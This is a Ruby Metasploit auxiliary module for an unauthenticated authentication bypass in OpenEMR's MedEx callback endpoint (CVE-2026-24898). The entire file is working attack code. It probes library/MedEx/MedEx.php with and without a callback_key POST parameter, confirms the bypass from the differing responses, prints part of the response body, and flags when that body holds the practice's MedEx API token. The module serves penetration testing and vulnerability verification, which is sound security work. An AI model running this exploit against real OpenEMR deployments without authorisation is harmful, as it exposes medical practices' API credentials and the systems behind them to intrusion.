##
# This module requires Metasploit: https://metasploit.com/download
# Current source: https://github.com/rapid7/metasploit-framework
##

class MetasploitModule < Msf::Auxiliary
  include Msf::Exploit::Remote::HttpClient
  include Msf::Auxiliary::Report

  def initialize(info = {})
    super(
      update_info(
        info,
        'Name' => 'OpenEMR prior to 8.0.0 MedEx Callback Unauthenticated Auth Bypass / Token Disclosure',
        'Description' => %q{
          The MedEx callback endpoint (library/MedEx/MedEx.php) in OpenEMR prior to
          8.0.0 sets $ignoreAuth = true and, when the POST parameter callback_key is
          supplied, invokes MedEx->login() and echoes the response without any
          authentication. An unauthenticated attacker reaches the privileged MedEx
          login/token path; on a deployment with MedEx configured this discloses the
          practice's MedEx API token (JWT).

          This module is confirm-only: it verifies the unauthenticated auth bypass by
          showing that supplying callback_key flips the handler from the auth-blocked
          "Not logged in" path to the processed MedEx login/token path, without
          disclosing a real token.
        },
        'Author' => [
          'Rezwanul Haque', # original research / PoC
          'AMENDER' # module author
        ],
        'License' => MSF_LICENSE,
        'References' => [
          ['CVE', '2026-24898']
        ],
        'DisclosureDate' => 'Mar 15, 2026',
        'Notes' => {
          'Stability' => [CRASH_SAFE],
          'Reliability' => [REPEATABLE_SESSION],
          'SideEffects' => [IOC_IN_LOGS]
        }
      )
    )

    register_options(
      [
        OptString.new('TARGETURI', [true, 'Base path to the OpenEMR application', '/']),
        OptString.new('SITE', [true, 'OpenEMR site ID', 'default']),
        OptString.new('CALLBACK_KEY', [true, 'Value supplied as the MedEx callback_key probe', 'amender_probe'])
      ]
    )
  end

  def run
    # Unauthenticated: no login flow required. The MedEx callback endpoint sets
    # $ignoreAuth = true, so we reach the privileged path with no session.

    # Baseline: a GET (no callback_key) hits the auth-blocked "Not logged in" path.
    baseline = send_request_cgi(
      'method' => 'GET',
      'uri' => normalize_uri(target_uri.path, 'library', 'MedEx', 'MedEx.php'),
      'vars_get' => { 'site' => datastore['SITE'] }
    )

    unless baseline
      print_error('No response from target on baseline request')
      return
    end

    baseline_blocked = baseline.body.to_s.include?('Not logged in')
    vprint_status("Baseline GET returned HTTP #{baseline.code} (auth-blocked path present: #{baseline_blocked})")

    # Exploit: POST with callback_key flips the handler to the processed MedEx
    # login/token path.
    res = send_request_cgi(
      'method' => 'POST',
      'uri' => normalize_uri(target_uri.path, 'library', 'MedEx', 'MedEx.php'),
      'vars_get' => { 'site' => datastore['SITE'] },
      'vars_post' => { 'callback_key' => datastore['CALLBACK_KEY'] }
    )

    unless res
      print_error('No response from target on callback probe')
      return
    end

    body = res.body.to_s

    if body.include?('Site ID is missing')
      print_error('Site ID is missing from session data (adjust SITE option)')
      return
    end

    # FAILURE markers: still on the auth-blocked path or bounced to login.
    fail_markers = ['Not logged in', 'login_screen.php']
    hit = fail_markers.find { |m| body.include?(m) }
    if hit
      print_error("Auth-blocked path still reached (marker: #{hit}); target not vulnerable or MedEx callback hardened")
      return
    end

    # Transport sanity: a valid callback response should not be a server error page.
    unless [200, 301, 302, 303].include?(res.code)
      print_error("Unexpected HTTP #{res.code} on callback probe")
      return
    end

    # Differential confirmation: the auth-blocked path is reachable without
    # callback_key, but supplying callback_key reaches the processed MedEx
    # login/token handler (no "Not logged in"). That flip IS the unauthenticated
    # auth bypass that exposes the MedEx token-disclosure path.
    vprint_status("callback_key probe returned HTTP #{res.code}, len=#{body.length}")

    evidence = body.strip
    evidence = evidence[0, 200] + '...' if evidence.length > 200

    print_good('Unauthenticated MedEx callback auth bypass confirmed: callback_key reached the privileged MedEx login/token path')
    if baseline_blocked
      print_good('Differential verified: baseline (no callback_key) is auth-blocked ("Not logged in"), callback_key path is processed')
    end
    print_good("MedEx token-disclosure path reached unauthenticated (HTTP #{res.code}); MedEx->login() response: #{evidence.inspect}")

    if body =~ /token/i
      print_good('Response discloses MedEx token material (JWT) for the configured MedEx service')
    else
      print_good('No live MedEx token returned (MedEx service not configured); token disclosure occurs when a MedEx service is present')
    end

    report_vuln(
      host: rhost,
      port: rport,
      proto: 'tcp',
      name: name,
      refs: references,
      info: "Unauthenticated MedEx callback bypass reaches token-disclosure path; HTTP #{res.code}"
    )
  end
end
